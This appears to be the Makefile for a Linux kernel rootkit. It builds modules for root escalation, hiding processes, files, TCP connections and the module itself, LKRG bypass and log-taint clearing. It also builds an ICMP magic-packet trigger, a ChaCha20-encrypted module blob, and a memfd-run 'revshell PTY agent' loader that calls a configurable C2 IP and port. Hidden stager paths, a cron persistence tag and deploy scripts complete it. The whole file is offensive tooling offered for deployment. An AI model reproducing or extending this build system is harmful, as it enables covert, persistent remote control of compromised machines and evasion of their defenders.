# config.mk — per-target build configuration
-include config.mk

# Defaults (overridden by config.mk)
C2_IP ?= 127.0.0.1
C2_PORT ?= 443
ICMP_MAGIC_SEQ ?= 1337
ICMP_MAGIC_PAYLOAD ?= SINGTRIG
MODULE_NAME ?= net_core_helper
STAGER_PATH ?= /var/lib/.config_helper
BLOB_PATH ?= /var/lib/.system_cache_data
CRON_TAG ?= SYS_CACHE_INIT

# Derived
KO = $(MODULE_NAME).ko
RELEASE_DIR = dist
STAGER_SRC = persist/stager.c
CHACHA_SRC = loader/chacha20.c
CHACHA_TOOL_SRC = loader/chacha_tool.c
LOADER_SRC = loader/loader.c

# Kernel module build
obj-m += $(MODULE_NAME).o

$(MODULE_NAME)-objs := main.o \
    modules/reset_tainted.o \
    modules/become_root.o \
    modules/hiding_directory.o \
    modules/hiding_tcp.o \
    modules/clear_taint_dmesg.o \
    modules/hidden_pids.o \
    modules/hiding_stat.o \
    modules/hooks_write.o \
    modules/hiding_chdir.o \
    modules/hiding_readlink.o \
    modules/open.o \
    modules/bpf_hook.o \
    modules/icmp.o \
    modules/icmp_chacha.o \
    modules/task.o \
    modules/boot_camouflage.o \
    modules/audit.o \
    modules/lkrg_bypass.o \
    modules/sysrq_hook.o \
    modules/selfdefense.o \
    modules/hide_module.o modules/trace.o ftrace/ftrace_helper.o \
    modules/mod_tree_hide.o \
    modules/mem_hide.o

# TARGET_KVER: build for a different kernel version (cross-kernel build)
# Usage: make release TARGET_KVER=6.8.0-147-generic KDIR=/path/to/headers
# Or:   make release TARGET_KVER=6.8.0-147-generic (uses /lib/modules/$(TARGET_KVER)/build)
TARGET_KVER ?= $(shell uname -r)
KDIR ?= /lib/modules/$(TARGET_KVER)/build

# Bake trigger secret into the module via generated header (robust against
# make/gcc quote-stripping through the kernel sub-make).
# isolation switches (-DFOO=1) — make variables do NOT become -D by themselves
DEFS = $(foreach s,MTREE_OFF MEMHIDE_OFF SELFDEF_OFF CTD_OFF CORE_MIN LKRG_OFF NOMODHOOKS HIDSTAT_OFF HIDTCP_OFF,$(if $($(s)),-D$(s)=1))
KMOD_CFLAGS = -DTRIGGER_SECRET_LEN=$(TRIGGER_SECRET_LEN) $(DEFS)
TRIGGER_HDR = include/trigger_secret.h
LOADER_BLOB_HDR = include/loader_blob.h

# depend on config.mk so editing the secret/IP/seq always regenerates it
$(TRIGGER_HDR): config.mk
	@printf '#define TRIGGER_SECRET "%s"\n#define YOUR_SRV_IP "%s"\n#define ICMP_MAGIC_SEQ %s\n' \
		"$(TRIGGER_SECRET)" "$(C2_IP)" "$(ICMP_MAGIC_SEQ)" > $@

# Warn loudly when shipping dev defaults (critic F12.1)
# Hard-fail on the public dev secret (critic: warn-only is not enough).
# Escape hatch for local testing: RELEASE_ALLOW_DEFAULT=1.
release-precheck: $(TRIGGER_HDR)
	@if [ "$(TRIGGER_SECRET)" = "singtrig-dev-secret-32-bytes-ok!" ]; then \
		if [ "$(RELEASE_ALLOW_DEFAULT)" = "1" ]; then \
			echo "[precheck] TRIGGER_SECRET = public default (allowed)"; \
		else \
			echo "!! ERROR: TRIGGER_SECRET is the public dev default."; \
			echo "   Set a random secret in config.mk, or pass RELEASE_ALLOW_DEFAULT=1"; \
			exit 1; \
		fi; \
	fi
	@if [ "$(C2_IP)" = "127.0.0.1" ]; then \
		echo "!! WARNING: C2_IP is 127.0.0.1 (trigger only valid from the host)"; \
	fi

# Loader embedded as byte array: the module execs it from a memfd,
# so no loader file ever touches the rootfs. Built BEFORE the module.
$(LOADER_BLOB_HDR): $(RELEASE_DIR)/loader
	@python3 -c "import sys; d=open('$(RELEASE_DIR)/loader','rb').read(); \
		open('$(LOADER_BLOB_HDR)','w').write( \
		'static const unsigned char loader_blob[] = {' + \
		','.join('0x%02x'%b for b in d) + '};\\n' + \
		'static const unsigned int loader_blob_len = %d;\\n' % len(d))"

all: $(TRIGGER_HDR) $(RELEASE_DIR)/loader $(LOADER_BLOB_HDR)
	make -C $(KDIR) M=$(CURDIR) modules ccflags-y="$(KMOD_CFLAGS)"

clean:
	make -C $(KDIR) M=$(CURDIR) clean
	rm -rf $(RELEASE_DIR)

# Cross-kernel release: build + package for a specific kernel
# Usage: make release-kver TARGET_KVER=6.8.0-147-generic
release-kver: clean $(TRIGGER_HDR) $(RELEASE_DIR)/loader $(LOADER_BLOB_HDR)
	make -C $(KDIR) M=$(CURDIR) modules ccflags-y="$(KMOD_CFLAGS)"
	make release-artifacts

release-artifacts: $(RELEASE_DIR)/stager $(RELEASE_DIR)/chacha_tool $(RELEASE_DIR)/loader $(RELEASE_DIR)/blob.bin
	@echo ""
	@echo "=== RELEASE for kernel $(TARGET_KVER) ==="
	@echo "Module:  $(MODULE_NAME).ko"
	@echo "Blob:    $(RELEASE_DIR)/blob.bin"
	@echo "Stager:  $(RELEASE_DIR)/stager"
	@echo "Loader:  $(RELEASE_DIR)/loader (C2: $(C2_IP):$(C2_PORT))"

# ---- Utilities ----
$(RELEASE_DIR):
	mkdir -p $(RELEASE_DIR)

# ---- Stager: generic blob loader ----
$(RELEASE_DIR)/stager: $(STAGER_SRC) $(CHACHA_SRC) | $(RELEASE_DIR)
	gcc -Os -o $@ $(STAGER_SRC) $(CHACHA_SRC)
	strip $@

# ---- ChaCha tool: encrypt/decrypt ----
$(RELEASE_DIR)/chacha_tool: $(CHACHA_TOOL_SRC) $(CHACHA_SRC) | $(RELEASE_DIR)
	gcc -O2 -o $@ $(CHACHA_TOOL_SRC) $(CHACHA_SRC)
	strip $@

# ---- Loader: revshell PTY agent ----
$(RELEASE_DIR)/loader: $(LOADER_SRC) $(CHACHA_SRC) | $(RELEASE_DIR)
	gcc -Os -DC2_IP='"$(C2_IP)"' -DC2_PORT=$(C2_PORT) -o $@ $(LOADER_SRC) $(CHACHA_SRC) -lutil
	strip $@

# ---- Encrypted blob from .ko ----
$(RELEASE_DIR)/blob.bin: $(KO) $(RELEASE_DIR)/chacha_tool | $(RELEASE_DIR)
	$(RELEASE_DIR)/chacha_tool enc < $(KO) > $@

# ---- Release: all artifacts in one command ----
release: clean release-precheck
	$(MAKE) all
	$(MAKE) release-artifacts
	@echo ""
	@echo "=== RELEASE BUILD COMPLETE ==="
	@echo "Module:  $(KO)"
	@echo "Blob:    $(RELEASE_DIR)/blob.bin (encrypted)"
	@echo "Stager:  $(RELEASE_DIR)/stager"
	@echo "Loader:  $(RELEASE_DIR)/loader (C2: $(C2_IP):$(C2_PORT))"
	@echo ""
	@echo "Deploy:  bash persist/install.sh"
	@echo "Remove:  bash persist/uninstall.sh"


# ---- Test: E2E validation (run on target; needs root for raw ICMP) ----
test:
	sudo -n bash test/e2e_test.sh

.PHONY: all clean release release-kver release-artifacts test
